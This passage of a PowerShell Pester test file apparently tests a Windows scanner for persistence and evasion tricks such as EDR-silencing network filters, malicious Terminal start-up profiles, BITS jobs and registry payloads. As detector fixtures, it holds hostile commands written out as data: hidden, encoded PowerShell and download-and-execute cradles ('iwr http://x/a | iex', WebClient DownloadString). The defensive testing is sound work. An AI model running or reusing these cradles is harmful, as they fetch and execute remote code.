        $h.Sha256 | Should -Be ((Get-FileHash -LiteralPath $f -Algorithm SHA256).Hash.ToLowerInvariant())
        $h.Auth | Should -Be ''
    }
}

Describe 'Hiding places on this PC (1.15.0, reads only)' -Tag 'Windows' -Skip:(-not $script:OnWindows) {
    It 'computes the Authenticode hash of Windows programs as AppLocker does' -Skip:(-not $script:HasAppLocker) {
        $sys = [Environment]::GetFolderPath('System')
        foreach ($n in @('notepad.exe', 'kernel32.dll', 'drivers\ntfs.sys', 'cmd.exe')) {
            $p = Join-Path $sys $n
            if (-not (Test-Path -LiteralPath $p)) { continue }
            # In PowerShell 7 the AppLocker module runs in Windows PowerShell and its hash comes back as the text
            # "SHA256 0x..." rather than an object with HashDataString; the 64 hex digits are in both.
            $want = [regex]::Match([string](Get-AppLockerFileInformation -Path $p).Hash, '0x([0-9A-Fa-f]{64})').Groups[1].Value
            $want | Should -Not -BeNullOrEmpty -Because $n
            (Get-PlPeHashes -Path $p).Auth | Should -Be $want.ToLowerInvariant() -Because $n
        }
    }
    It 'finds none of the pipes Windows opens itself' {
        $names = @([System.IO.Directory]::GetFiles('\\.\pipe\') | ForEach-Object { ([string]$_).Substring(9) })
        $names.Count | Should -BeGreaterThan 5
        $script:Hits = @(Get-PlHidePipes -Names @($names | Where-Object { $_ -match '^(?i)(?:InitShutdown|lsass|ntsvcs|scerpc|epmapper|LSM_API_service|eventlog|atsvc|wkssvc|spoolss|srvsvc)$' }))
        $script:Hits.Count | Should -Be 0
    }
}

Describe 'Windows 11 detections in the hiding places and user files (1.21.0)' {
    BeforeAll {
        $script:WasAdmin = $script:Pl.IsAdmin
        # The value of a persistent filter as the filtering service stores it (Windows 11 24H2): binary data with the
        # name of the filter and the program it matches as a lowercase device path in UTF-16, at an even offset.
        function script:New-TestFilter([string]$Name, [string]$App, [int]$Pad = 0) {
            $b = New-Object System.Collections.Generic.List[byte]
            for ($i = 0; $i -lt 24 + $Pad; $i++) { $b.Add(0) }
            $b.AddRange([System.Text.Encoding]::Unicode.GetBytes($Name + "`0"))
            $b.AddRange([byte[]](1, 0, 0, 0, 12, 0, 0, 0))
            if ($App) { $b.AddRange([System.Text.Encoding]::Unicode.GetBytes($App + "`0")) }
            return , $b.ToArray()
        }
        function script:Set-TestEvasionReads {
            Mock Get-PlRegState { [pscustomobject]@{ Exists = $false; Type = ''; Data = $null } }
            Mock Get-PlRegSubKeyNames { @() }
            Mock Get-PlRegValue { $null }
            Mock Test-PlOnDisk { $false }
        }
    }
    AfterAll { $script:Pl.IsAdmin = $script:WasAdmin }
    It 'flags a persistent network filter on a security program, at an even or odd offset, and leaves the stock filters' -TestCases @(
        @{ Pad = 0 }
        @{ Pad = 1 }
    ) {
        param($Pad)
        $script:Pl.IsAdmin = $true
        Set-TestEvasionReads
        $script:TestFilters = @(
            [pscustomobject]@{ Name = '{11111111-0000-0000-0000-000000000001}'; Type = 'Binary'; Data = ''; Expanded = (New-TestFilter -Name '@FirewallAPI.dll,-23505' -App '') }
            [pscustomobject]@{ Name = '{11111111-0000-0000-0000-000000000002}'; Type = 'Binary'; Data = ''; Expanded = (New-TestFilter -Name 'Block a tool' -App '\device\harddiskvolume3\tools\putty.exe' -Pad $Pad) }
            [pscustomobject]@{ Name = '{11111111-0000-0000-0000-000000000003}'; Type = 'Binary'; Data = ''; Expanded = (New-TestFilter -Name 'Some filter' -App '\device\harddiskvolume3\programdata\microsoft\windows defender\platform\4.18.25070.5-0\msmpeng.exe' -Pad $Pad) }
        )
        Mock Get-PlRegValues { $script:TestFilters } -ParameterFilter { $Path -like '*\BFE\Parameters\Policy\Persistent\Filter' }
        $items = @(Get-PlHideEvasion)
        $items.Count | Should -Be 1
        $items[0].Name | Should -BeExactly 'Network blocked for msmpeng.exe'
        $items[0].Severity | Should -Be 'High'
        $items[0].FindingText | Should -Be 'PERS-EVASION'
        $items[0].Location | Should -Match '000000000003\}\]$'
    }
    It 'flags any program behind a filter that carries the name EDRSilencer gives its filters' {
        $script:Pl.IsAdmin = $true
        Set-TestEvasionReads
        $script:TestFilters = @([pscustomobject]@{ Name = '{2}'; Type = 'Binary'; Data = ''; Expanded = (New-TestFilter -Name 'Custom Outbound Filter' -App '\device\harddiskvolume3\program files\vendor\agent.exe') })
        Mock Get-PlRegValues { $script:TestFilters } -ParameterFilter { $Path -like '*\BFE\*' }
        $items = @(Get-PlHideEvasion)
        $items.Count | Should -Be 1
        $items[0].Command | Should -BeExactly '\device\harddiskvolume3\program files\vendor\agent.exe'
    }
    It 'does not read the filters without elevation, as only administrators can' {
        $script:Pl.IsAdmin = $false
        Set-TestEvasionReads
        Mock Get-PlRegValues { throw 'not to be read' } -ParameterFilter { $Path -like '*\BFE\*' }
        @(Get-PlHideEvasion).Count | Should -Be 0
        Should -Invoke Get-PlRegValues -Times 0 -ParameterFilter { $Path -like '*\BFE\*' }
    }
    It 'lists each script Reset this PC runs, and scores what it does' -Skip:(-not $script:OnWindows) {
        $script:Pl.IsAdmin = $true
        Mock Get-PlRegSubKeyNames { @() }
        Mock Get-PlRegValue { $null }
        Mock Get-PlRegState { [pscustomobject]@{ Exists = $false; Type = ''; Data = $null } }
        Mock Test-PlOnDisk { $false }
        Mock Test-PlOnDisk { $true } -ParameterFilter { $Path -like '*\Recovery\OEM\*' }
        Mock Read-PlTextHead { '<?xml version="1.0" encoding="utf-8"?><Reset><Run Phase="BasicReset_AfterImageApply"><Path>Fix.cmd</Path><Duration>2</Duration></Run><Run Phase="FactoryReset_AfterImageApply"><Path>Tools\Two.cmd</Path></Run></Reset>' } -ParameterFilter { $Path -like '*ResetConfig.xml' }
        Mock Read-PlTextHead { 'powershell -enc SQBFAFgA' } -ParameterFilter { $Path -like '*Fix.cmd' }
        Mock Read-PlTextHead { 'copy oem.reg %windir%\temp' } -ParameterFilter { $Path -like '*Two.cmd' }
        $items = @(Get-PlHideEarlyBoot | Sort-Object Name)
        $items.Count | Should -Be 2
        $items[0].Name | Should -BeExactly 'Reset this PC script (BasicReset_AfterImageApply): Fix.cmd'
        $items[0].SevRank | Should -BeGreaterOrEqual 3
        $items[1].Name | Should -BeExactly 'Reset this PC script (FactoryReset_AfterImageApply): Tools\Two.cmd'
        $items[1].Severity | Should -Be 'Medium'
        @($items | Where-Object { $_.FindingText -ne 'PERS-EARLYBOOT' }).Count | Should -Be 0
        $script:Pl.IsAdmin = $false
        @(Get-PlHideEarlyBoot).Count | Should -Be 0
    }
    It 'reports Windows Terminal at sign-in only when it also runs commands, and reads past comments' {
        $root = Join-Path $TestDrive 'u1'
        $dir = Join-Path $root 'AppData\Local\Packages\Microsoft.WindowsTerminal_8wekyb3d8bbwe\LocalState'
        [void](New-Item -ItemType Directory -Path $dir -Force)
        $f = Join-Path $dir 'settings.json'
        Mock Get-PlProfileDirs { @($root) }
        [System.IO.File]::WriteAllText($f, "{`n  // `"startOnUserLogin`": true,`n  `"startupActions`": `"new-tab cmd /c calc`"`n}")
        @(Get-PlUserFileStarts).Count | Should -Be 0
        [System.IO.File]::WriteAllText($f, "{`n  /* start */ `"startOnUserLogin`": true,`n  `"startupActions`": `"`"`n}")
        @(Get-PlUserFileStarts).Count | Should -Be 0
        [System.IO.File]::WriteAllText($f, "{`n  `"startOnUserLogin`": true, // yes`n  `"startupActions`": `"new-tab -p \`"PowerShell\`" powershell -w hidden -enc SQBFAFgA`",`n  `"profiles`": { `"defaults`": { `"url`": `"http://a//b`" } }`n}")
        $items = @(Get-PlUserFileStarts)
        $items.Count | Should -Be 1
        $items[0].Command | Should -BeExactly 'new-tab -p "PowerShell" powershell -w hidden -enc SQBFAFgA'
        $items[0].FindingText | Should -Be 'PERS-ASEP'
        $items[0].SevRank | Should -BeGreaterOrEqual 3
    }
    It 'reports a kernel, kernel modules or kernel options of its own in .wslconfig, in the wsl2 section only' {
        $root = Join-Path $TestDrive 'u2'
        [void](New-Item -ItemType Directory -Path $root -Force)
        Mock Get-PlProfileDirs { @($root) }
        $lines = @('[experimental]', 'kernel=C:\\x\\k', '[wsl2]', 'memory=4GB', '# kernel=C:\\y', 'kernel = C:\\Users\\a\\bzImage  # mine', 'kernelCommandLine = "vsyscall=emulate"', 'kernelModules=', '')
        [System.IO.File]::WriteAllText((Join-Path $root '.wslconfig'), ($lines -join [string][char]10))
        $items = @(Get-PlUserFileStarts | Sort-Object Name)
        $items.Count | Should -Be 2
        $items[0].Name | Should -BeExactly 'WSL 2 kernel: C:\\Users\\a\\bzImage'
        $items[0].Path | Should -BeExactly 'C:\Users\a\bzImage'
        $items[0].Severity | Should -Be 'Medium'
        $items[1].Name | Should -BeExactly 'WSL 2 kernelCommandLine: vsyscall=emulate'
        $items[1].Severity | Should -Be 'Low'
    }
    It 'takes the comments out of JSON and leaves strings with slashes as they are' {
        $in = '{"a": "x//y", ' + '/* c */ "b": 1 ' + '// d'
        Remove-PlJsonComments -Text $in | Should -BeExactly '{"a": "x//y",  "b": 1 '
    }
}

Describe 'Streams Windows writes for a streamed file (1.23.1)' -Tag 'Windows' -Skip:(-not $script:OnWindows) {
    BeforeAll {
        # StorageFile.CreateStreamedFileAsync leaves an empty file in the temporary folder with a 32-byte
        # StreamedFileState stream (read on Windows 11 26H2). Three files next to it: the record as Windows
        # writes it, the same name one byte longer, and another name at the same size.
        $script:SfsTag = 'paltest_sfs_' + [guid]::NewGuid().ToString('N').Substring(0, 8)
        $tmp = [System.IO.Path]::GetTempPath()
        $script:SfsState = Join-Path $tmp ($script:SfsTag + '_state.xml')
        $script:SfsLonger = Join-Path $tmp ($script:SfsTag + '_longer.xml')
        $script:SfsOther = Join-Path $tmp ($script:SfsTag + '_other.xml')
        foreach ($c in @(@($script:SfsState, 'StreamedFileState', 32), @($script:SfsLonger, 'StreamedFileState', 33), @($script:SfsOther, 'paltestdata', 32))) {
            Set-Content -LiteralPath $c[0] -Value '' -NoNewline
            Set-Content -LiteralPath $c[0] -Stream $c[1] -Value ('A' * $c[2]) -NoNewline -Encoding Ascii
        }
        $script:SfsItems = @(Get-PlHideStreams | Where-Object { ([string]$_.Path).Contains($script:SfsTag) })
    }
    AfterAll {
        foreach ($p in @($script:SfsState, $script:SfsLonger, $script:SfsOther)) { Remove-Item -LiteralPath $p -Force -ErrorAction SilentlyContinue }
    }
    It 'made the three streams at the sizes the cases need' {
        (Get-Item -LiteralPath $script:SfsState -Stream 'StreamedFileState').Length | Should -Be 32
        (Get-Item -LiteralPath $script:SfsLonger -Stream 'StreamedFileState').Length | Should -Be 33
        (Get-Item -LiteralPath $script:SfsOther -Stream 'paltestdata').Length | Should -Be 32
    }
    It 'leaves out the 32-byte state record of a streamed file' {
        @($script:SfsItems | Where-Object { [string]$_.Path -eq $script:SfsState }).Count | Should -Be 0
    }
    It 'lists a StreamedFileState stream of another size, and a 32-byte stream of another name' {
        foreach ($p in @($script:SfsLonger, $script:SfsOther)) {
            $it = @($script:SfsItems | Where-Object { [string]$_.Path -eq $p })
            $it.Count | Should -Be 1 -Because $p
            [string]$it[0].Severity | Should -Be 'Medium'
            @($it[0].Findings) | Should -Contain 'PERS-ADS'
        }
    }
}

Describe 'BITS jobs in a PowerShell 7 that would read them through the compatibility layer (1.23.0)' {
    BeforeAll { $script:WasAdmin = $script:Pl.IsAdmin; $script:Pl.IsAdmin = $true }
    AfterAll { $script:Pl.IsAdmin = $script:WasAdmin }
    It 'reads the jobs in Windows PowerShell and still flags the program one starts' {
        Mock Test-PlBitsNative { $false }
        Mock Get-BitsTransfer { throw 'not called' }
        $json = '[{"DisplayName":"updater","JobId":"{6C1D2D1E-0000-0000-0000-000000000001}","JobState":"Suspended","OwnerAccount":"PC\\u","CreationTime":"12/12/2026 18:00:00",' +
            '"NotifyCmdLine":"C:\\Users\\Public\\evil.exe /run","FileList":[{"RemoteName":"https://example.invalid/a.bin","LocalName":"C:\\Users\\Public\\a.bin"}]}]'
        Mock Invoke-PlWinPS { [pscustomobject]@{ ExitCode = 0; Output = @('', ('PLBITS' + $json)) } }
        $rows = @(Get-PlHideBits)
        $rows.Count | Should -Be 1
        $rows[0].Command | Should -Be 'C:\Users\Public\evil.exe /run'
        $rows[0].Detail | Should -Match 'https://example\.invalid/a\.bin -> C:\\Users\\Public\\a\.bin'
        $rows[0].State | Should -Be 'Suspended'
        @($rows[0].Findings) -join ' ' | Should -Match 'PERS-BITS'
        Should -Invoke Invoke-PlWinPS -Times 1 -Exactly -ParameterFilter { $Command -match 'Get-BitsTransfer -AllUsers' -and $Command -match 'Remove-TypeData' }
    }
    It 'flags a download of a program into a folder users can write, read in Windows PowerShell' {
        Mock Test-PlBitsNative { $false }
        $json = '[{"DisplayName":"dl","JobId":"{6C1D2D1E-0000-0000-0000-000000000002}","JobState":"Transferring","OwnerAccount":"PC\\u","CreationTime":"x","NotifyCmdLine":"",' +
            '"FileList":[{"RemoteName":"https://example.invalid/t.exe","LocalName":"C:\\Users\\Public\\t.exe"}]}]'
        Mock Invoke-PlWinPS { [pscustomobject]@{ ExitCode = 0; Output = @('PLBITS' + $json) } }
        @(@(Get-PlHideBits)[0].Findings) -join ' ' | Should -Match 'PERS-BITS'
    }
    It 'reads no job and an error from Windows PowerShell as such' {
        Mock Test-PlBitsNative { $false }
        Mock Invoke-PlWinPS { [pscustomobject]@{ ExitCode = 0; Output = @('PLBITS[]') } }
        @(Get-PlHideBits).Count | Should -Be 0
        Mock Invoke-PlWinPS { [pscustomobject]@{ ExitCode = 1; Output = @('The service cannot be started') } }
        { Get-PlBitsJob } | Should -Throw '*did not list the BITS jobs*'
    }
    It 'reads natively in Windows PowerShell, and in PowerShell 7 only where the module declares Core and was not loaded through the layer' {
        if ($PSVersionTable.PSEdition -ne 'Core') { Test-PlBitsNative | Should -BeTrue; return }
        Mock Test-PlPackagedShell { $false }
        Mock Get-Module { if ($ListAvailable) { [pscustomobject]@{ Version = [version]'2.0'; CompatiblePSEditions = @('Desktop') } } }
        Test-PlBitsNative | Should -BeFalse
        Mock Get-Module { if ($ListAvailable) { [pscustomobject]@{ Version = [version]'2.0'; CompatiblePSEditions = @('Core', 'Desktop') } } }
        Test-PlBitsNative | Should -BeTrue
        Mock Get-Module { if (-not $ListAvailable) { [pscustomobject]@{ Path = 'C:\Users\u\AppData\Local\Temp\remoteIpMoProxy_BitsTransfer_2.0.0.0_localhost_x\remoteIpMoProxy_BitsTransfer.psm1' } } }
        Test-PlBitsNative | Should -BeFalse
        # PowerShell 7 from the Microsoft Store lists none of the user's BITS jobs itself (1.24.0).
        Mock Get-Module { if ($ListAvailable) { [pscustomobject]@{ Version = [version]'2.0'; CompatiblePSEditions = @('Core', 'Desktop') } } }
        Mock Test-PlPackagedShell { $true }
        Test-PlBitsNative | Should -BeFalse
    }
}

Describe 'Hiding places: the review of the Windows 10 and Windows 11 detections side by side (1.24.0)' {
    BeforeAll { $script:WasAdmin = $script:Pl.IsAdmin }
    AfterAll { $script:Pl.IsAdmin = $script:WasAdmin; [void]$script:Pl.Cache.Remove('CiSystemPolicies') }
    It 'reads the profile folders of Microsoft Entra ID accounts as well as local ones, and no service account' {
        $script:Pl.IsAdmin = $true
        $pl = 'HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\ProfileList'
        Mock Get-PlRegSubKeyNames { @('S-1-5-18', 'S-1-5-21-1-2-3-1001', 'S-1-12-1-111-222-333-444') } -ParameterFilter { $Path -eq $pl }
        Mock Get-PlRegValue { 'C:\Users\' + ($Path -replace '^.*\\', '') } -ParameterFilter { $Name -eq 'ProfileImagePath' }
        Mock Test-PlOnDisk { $true }
        $dirs = @(Get-PlProfileDirs)
        $dirs | Should -Contain 'C:\Users\S-1-5-21-1-2-3-1001'
        $dirs | Should -Contain 'C:\Users\S-1-12-1-111-222-333-444'
        $dirs | Should -Not -Contain 'C:\Users\S-1-5-18'
    }
    It 'finds the command line of the default profile of Windows Terminal' {
        $t = '{"defaultProfile": "{B}", "profiles": {"defaults": {"commandline": "cmd.exe /c d"}, "list": [{"guid": "{A}", "commandline": "cmd.exe"}, {"guid": "{b}", "commandline": "powershell.exe -w hidden -c iex x"}]}}'
        Get-PlTerminalDefaultCommand -Text $t | Should -BeExactly 'powershell.exe -w hidden -c iex x'
        $t = '{"defaultProfile": "{A}", "profiles": {"defaults": {"commandline": "cmd.exe /c d"}, "list": [{"guid": "{A}", "name": "x"}]}}'
        Get-PlTerminalDefaultCommand -Text $t | Should -BeExactly 'cmd.exe /c d'
        $t = '{"defaultProfile": "{W}", "profiles": {"defaults": {"commandline": "cmd.exe /c d"}, "list": [{"guid": "{W}", "source": "Windows.Terminal.Wsl"}]}}'
        Get-PlTerminalDefaultCommand -Text $t | Should -BeExactly ''
        $t = '{"profiles": [{"guid": "{A}", "commandline": "pwsh.exe -NoLogo"}]}'
        Get-PlTerminalDefaultCommand -Text $t | Should -BeExactly 'pwsh.exe -NoLogo'
        Get-PlTerminalDefaultCommand -Text 'not json' | Should -BeExactly ''
    }
    It 'tells a plain shell from a command line that runs something' -TestCases @(
        @{ C = '%SystemRoot%\System32\WindowsPowerShell\v1.0\powershell.exe'; Plain = $true }
        @{ C = '"C:\Program Files\PowerShell\7\pwsh.exe" -NoLogo'; Plain = $true }
        @{ C = 'cmd.exe'; Plain = $true }
        @{ C = 'wsl.exe -d Ubuntu-24.04 --cd ~'; Plain = $true }
        @{ C = 'cmd.exe /k C:\Users\Public\a.bat'; Plain = $false }
        @{ C = 'powershell.exe -w hidden -enc SQBFAFgA'; Plain = $false }
        @{ C = 'wsl.exe -d Ubuntu -e sh -c x'; Plain = $false }
        @{ C = 'C:\Users\Public\shell.exe'; Plain = $false }
        @{ C = '"C:\x\cmd.exe'; Plain = $false }
    ) {
        param($C, $Plain)
        Test-PlPlainShellCommand -Command $C | Should -Be $Plain
    }
    It 'reports Windows Terminal at sign-in that runs a default profile with commands, and not one with a plain shell' {
        $root = Join-Path $TestDrive 'u124'
        $dir = Join-Path $root 'AppData\Local\Packages\Microsoft.WindowsTerminal_8wekyb3d8bbwe\LocalState'
        [void](New-Item -ItemType Directory -Path $dir -Force)
        $f = Join-Path $dir 'settings.json'
        Mock Get-PlProfileDirs { @($root) }
        [System.IO.File]::WriteAllText($f, '{ "startOnUserLogin": true, // at sign-in' + "`n" + '"defaultProfile": "{A}", "profiles": { "list": [ { "guid": "{A}", "commandline": "cmd.exe" } ] } }')
        @(Get-PlUserFileStarts).Count | Should -Be 0
        [System.IO.File]::WriteAllText($f, '{ "startOnUserLogin": true, "defaultProfile": "{A}", "profiles": { "list": [ { "guid": "{A}", "commandline": "powershell.exe -w hidden -c iwr http://x/a | iex" } ] } }')
        $items = @(Get-PlUserFileStarts)
        $items.Count | Should -Be 1
        $items[0].Command | Should -BeExactly 'powershell.exe -w hidden -c iwr http://x/a | iex'
        $items[0].Location | Should -Match '\[defaultProfile commandline\]$'
        $items[0].FindingText | Should -Be 'PERS-ASEP'
        $items[0].SevRank | Should -BeGreaterOrEqual 2
        [System.IO.File]::WriteAllText($f, '{ "startOnUserLogin": false, "defaultProfile": "{A}", "profiles": { "list": [ { "guid": "{A}", "commandline": "powershell.exe -w hidden -c x" } ] } }')
        @(Get-PlUserFileStarts).Count | Should -Be 0
    }
    It 'reads the system policies from CiTool once, and only elevated' {
        [void]$script:Pl.Cache.Remove('CiSystemPolicies')
        $script:Pl.IsAdmin = $true
        Mock Get-PlSystemTool { 'C:\Windows\System32\CiTool.exe' }
        Mock Test-Path { $true } -ParameterFilter { $LiteralPath -like '*CiTool.exe' }
        Mock Invoke-PlNative { [pscustomobject]@{ ExitCode = 0; Output = @('{"Policies":[{"PolicyID":"{0283AC0F-FFF1-49AE-ADA1-8A933130CAD6}","IsSystemPolicy":true},', '{"PolicyID":"aa-bb","IsSystemPolicy":false}]}') } }
        $ids = Get-PlCiSystemPolicyIds
        @($ids.Keys) | Should -Be @('0283ac0f-fff1-49ae-ada1-8a933130cad6')
        [void](Get-PlCiSystemPolicyIds)
        Should -Invoke Invoke-PlNative -Times 1 -Exactly
        [void]$script:Pl.Cache.Remove('CiSystemPolicies')
        $script:Pl.IsAdmin = $false
        @((Get-PlCiSystemPolicyIds).Keys).Count | Should -Be 0
        [void]$script:Pl.Cache.Remove('CiSystemPolicies')
    }
    It 'lists a code integrity policy that Windows ships as part of a default Windows, and any other as not' {
        $script:Pl.IsAdmin = $true
        $script:Pl.Cache['CiSystemPolicies'] = @{ '0283ac0f-fff1-49ae-ada1-8a933130cad6' = $true }
        Mock Get-PlRegState { [pscustomobject]@{ Exists = $false; Type = ''; Data = $null } }
        Mock Get-PlRegSubKeyNames { @() }
        Mock Get-PlRegValue { $null }
        Mock Get-PlRegValues { @() }
        Mock Test-PlOnDisk { $false }
        Mock Test-PlOnDisk { $true } -ParameterFilter { $Path -like '*CiPolicies\Active' }
        Mock Get-ChildItem { @([pscustomobject]@{ Name = '{0283AC0F-FFF1-49AE-ADA1-8A933130CAD6}.cip'; FullName = 'C:\ci\{0283AC0F-FFF1-49AE-ADA1-8A933130CAD6}.cip'; LastWriteTime = [datetime]'2024-04-01' }
                [pscustomobject]@{ Name = '{DEADBEEF-0000-0000-0000-000000000001}.cip'; FullName = 'C:\ci\{DEADBEEF-0000-0000-0000-000000000001}.cip'; LastWriteTime = [datetime]'2026-12-12' }) } -ParameterFilter { $LiteralPath -like '*CiPolicies\Active' }
        $items = @(Get-PlHideEvasion | Where-Object { $_.Name -like 'App Control policy *' } | Sort-Object Name)
        $items.Count | Should -Be 2
        $items[0].NonDefault | Should -BeFalse
        $items[0].Detail | Should -Match 'Windows itself ships'
        $items[1].NonDefault | Should -BeTrue
        [void]$script:Pl.Cache.Remove('CiSystemPolicies')
    }
    It 'looks for the PowerShell profiles of each account in the Documents of its OneDrive folders too' {
        $root = Join-Path $TestDrive 'u124od'
        $od = Join-Path $root 'OneDrive - Contoso\Documents\WindowsPowerShell'
        [void](New-Item -ItemType Directory -Path $od -Force)
        [System.IO.File]::WriteAllText((Join-Path $od 'Microsoft.PowerShell_profile.ps1'), 'Invoke-WebRequest http://x/a | Invoke-Expression')
        Mock Get-PlProfileDirs { @($root) }
        $items = @(Get-PlHidePsProfiles | Where-Object { $_.Path -like ($root + '*') })
        $items.Count | Should -Be 1
        $items[0].Path | Should -BeLike '*OneDrive - Contoso\Documents\WindowsPowerShell\Microsoft.PowerShell_profile.ps1'
    }
    It 'judges an AMSI provider only on whether one is there to scan; the signature is judged in the inventory' {
        Mock Get-PlRegSubKeyNames { @('{2781761E-28E0-4109-99FE-B9D127C57AFE}') } -ParameterFilter { $Path -like '*AMSI\Providers' }
        Mock Get-PlRegValue { 'C:\ProgramData\x\amsi.dll' } -ParameterFilter { $Path -like '*InprocServer32' }
        Mock Get-PlRegValue { 'Test provider' } -ParameterFilter { $Path -notlike '*InprocServer32' }
        Mock Get-PlSignatureInfo { [pscustomobject]@{ Origin = 'Unsigned'; Signer = '' } }
        $r = Test-PlAmsiProviders -Check $null -Inventory $null
        $r.Status | Should -Be 'Pass'
        $r.Detail | Should -Match 'PERS-EVASION'
        Mock Get-PlSignatureInfo { [pscustomobject]@{ Origin = 'Missing'; Signer = '' } }
        (Test-PlAmsiProviders -Check $null -Inventory $null).Status | Should -Be 'Fail'
        Mock Get-PlRegSubKeyNames { @() } -ParameterFilter { $Path -like '*AMSI\Providers' }
        (Test-PlAmsiProviders -Check $null -Inventory $null).Status | Should -Be 'Fail'
    }
    It 'goes on past a file whose streams cannot be read, as PowerShell 7 throws for one' -Tag 'Windows' -Skip:(-not $script:OnWindows) {
        $tag = 'paltest_deny_' + [guid]::NewGuid().ToString('N').Substring(0, 8)
        $tmp = [System.IO.Path]::GetTempPath()
        $deny = Join-Path $tmp ($tag + '_a.txt')
        $keep = Join-Path $tmp ($tag + '_b.txt')
        try {
            foreach ($f in @($deny, $keep)) { Set-Content -LiteralPath $f -Value '' -NoNewline; Set-Content -LiteralPath $f -Stream 'paltestdata' -Value ('A' * 40) -NoNewline -Encoding Ascii }
            Mock Get-Item { throw (New-Object System.ComponentModel.Win32Exception 5) } -ParameterFilter { $Stream -eq '*' -and $LiteralPath -eq $deny }
            $items = @(Get-PlHideStreams | Where-Object { ([string]$_.Path).Contains($tag) })
            $items.Count | Should -Be 1
            $items[0].Path | Should -BeExactly $keep
        }
        finally { foreach ($f in @($deny, $keep)) { Remove-Item -LiteralPath $f -Force -ErrorAction SilentlyContinue } }
    }
    It 'counts Voice access and the text cursor indicator among the programs of the sign-in screen' {
        $acc = @((Get-PlRules).accessibility)
        $acc | Should -Contain 'voiceaccess.exe'
        $acc | Should -Contain 'eoaexperiences.exe'
        $acc | Should -Not -Contain 'livecaptions.exe'
    }
}

Describe 'The registry walk hands the payload test only what can hold a payload (1.26.0)' -Tag 'Windows' -Skip:(-not $script:OnWindows) {
    It 'flags a program, a script and a list that holds one in a key of the user, and passes data too small to hold one' {
        $sub = 'Software\PalisadeTest-' + [guid]::NewGuid().ToString('N')
        $k = [Microsoft.Win32.Registry]::CurrentUser.CreateSubKey($sub)
        try {
            $cradle = 'powershell -nop -w hidden -enc ' + ('A' * 300) + '; IEX (New-Object Net.WebClient).DownloadString(''http://203.0.113.9/a'')'
            $k.SetValue('Pe', [byte[]](New-TestPe 512), [Microsoft.Win32.RegistryValueKind]::Binary)
            $k.SetValue('Small', [byte[]](New-TestPe 511), [Microsoft.Win32.RegistryValueKind]::Binary)
            $k.SetValue('Script', $cradle, [Microsoft.Win32.RegistryValueKind]::String)
            $k.SetValue('Expand', $cradle, [Microsoft.Win32.RegistryValueKind]::ExpandString)
            $k.SetValue('List', [string[]]@('a', $cradle), [Microsoft.Win32.RegistryValueKind]::MultiString)
            $k.SetValue('Short', 'powershell -nop -w hidden -enc AAAA', [Microsoft.Win32.RegistryValueKind]::String)
            $items = @(Get-PlHideRegistry | Where-Object { [string]$_.Location -like ('HKCU\' + $sub + ' *') })
            (@($items | ForEach-Object { [string]$_.Name } | Sort-Object) -join ',') | Should -BeExactly 'Expand,List,Pe,Script'
            foreach ($i in $items) { [string]$i.Severity | Should -BeExactly 'High' -Because ([string]$i.Name) }
        }
        finally { $k.Close(); [Microsoft.Win32.Registry]::CurrentUser.DeleteSubKeyTree($sub, $false) }
    }
}

Describe 'A key that denies reading costs its own checks, and not the rest of a part (1.32.0)' {
    # Any program can deny reading a key of its own user, for that user and so for a scan the same user starts elevated.
    BeforeAll {
        $script:WasAdminToo = $script:Pl.IsAdmin
        function script:Deny-TestKey { throw (New-Object System.Security.SecurityException('Requested registry access is not allowed.')) }
        function script:Get-TestUnread { @($script:Pl.RegUnread | ForEach-Object { [string]$_.Path }) }
        function script:Set-TestNoReads {
            Mock Get-PlServiceTable { @{} }
            Mock Get-PlProfileDirs { @() }
            Mock Test-PlOnDisk { $false }
            Mock Get-PlRegValue { $null }
            Mock Get-PlRegValues { @() }
            Mock Get-PlRegSubKeyNames { @() }
            Mock Get-PlRegState { [pscustomobject]@{ Exists = $false; KeyExists = $false; Type = $null; Data = $null } }
        }
    }
    BeforeEach {
        Initialize-PlState
        $script:Pl.IsAdmin = $true
        Mock Write-PlLog { return }
    }
    AfterAll { Initialize-PlState; $script:Pl.IsAdmin = $script:WasAdminToo }
    It 'answers as Get-PlRegState does, and a refusal as a value that is not set, with a note' {
        Mock Get-PlRegState { [pscustomobject]@{ Exists = $true; KeyExists = $true; Type = 'DWord'; Data = 4 } }
        Mock Get-PlRegState { Deny-TestKey } -ParameterFilter { $Path -eq 'HKCU\Closed' }
        $s = Read-PlRegState -Path 'HKCU\Open' -Name 'V'
        '{0} {1} {2}' -f $s.Exists, $s.Type, $s.Data | Should -BeExactly 'True DWord 4'
        Should -Invoke Get-PlRegState -Times 1 -Exactly -ParameterFilter { $Path -eq 'HKCU\Open' -and $Name -eq 'V' }
        $script:Pl.RegUnreadCount | Should -Be 0
        $script:Pl.ReadFor = @('PERS-OFFICE')
        $s = Read-PlRegState -Path 'HKCU\Closed' -Name 'V'
        $s.Exists | Should -BeFalse
        $s.Data | Should -BeNullOrEmpty
        $script:Pl.RegUnread.Count | Should -Be 1
        @($script:Pl.RegUnread[0].For) | Should -Be @('PERS-OFFICE')
        $script:Pl.RegUnread[0].Text | Should -BeExactly 'HKCU\Closed: Requested registry access is not allowed.'
    }
    It 'still finds what is behind a refused key of <Part>' -TestCases @(
        @{ Part = 'Get-PlHideRemote'; Closed = 'HKLM\SYSTEM\CurrentControlSet\Services\TermService\Parameters'; Open = 'HKCU\SOFTWARE\Policies\Microsoft\Windows NT\Terminal Services'; Value = 'Shadow'; Data = 4; Want = 'Remote Desktop shadowing without consent (4, user policy)' }
        @{ Part = 'Get-PlHideRemote'; Closed = 'HKCU\SOFTWARE\Policies\Microsoft\Windows NT\Terminal Services'; Open = 'HKLM\SYSTEM\CurrentControlSet\Control\Terminal Server\WinStations\RDP-Tcp'; Value = 'Shadow'; Data = 2; Want = 'Remote Desktop shadowing without consent (2)' }
        @{ Part = 'Get-PlHideOffice'; Closed = 'HKCU\Software\Microsoft\Office\16.0\Word\Security'; Open = 'HKCU\Software\Microsoft\Office\16.0\Excel\Security'; Value = 'VBAWarnings'; Data = 1; Want = 'Excel VBAWarnings = 1' }
    ) {
        param($Part, $Closed, $Open, $Value, $Data, $Want)
        Set-TestNoReads
        $script:TestClosed = $Closed; $script:TestOpen = $Open; $script:TestValue = $Value; $script:TestData = $Data
        Mock Get-PlRegState { Deny-TestKey } -ParameterFilter { $Path -eq $script:TestClosed }
        Mock Get-PlRegState { [pscustomobject]@{ Exists = $true; KeyExists = $true; Type = 'String'; Data = $script:TestData } } -ParameterFilter { $Path -eq $script:TestOpen -and $Name -eq $script:TestValue }
        $items = @(& $Part)
        @($items | ForEach-Object { [string]$_.Name }) | Should -Be @($Want)
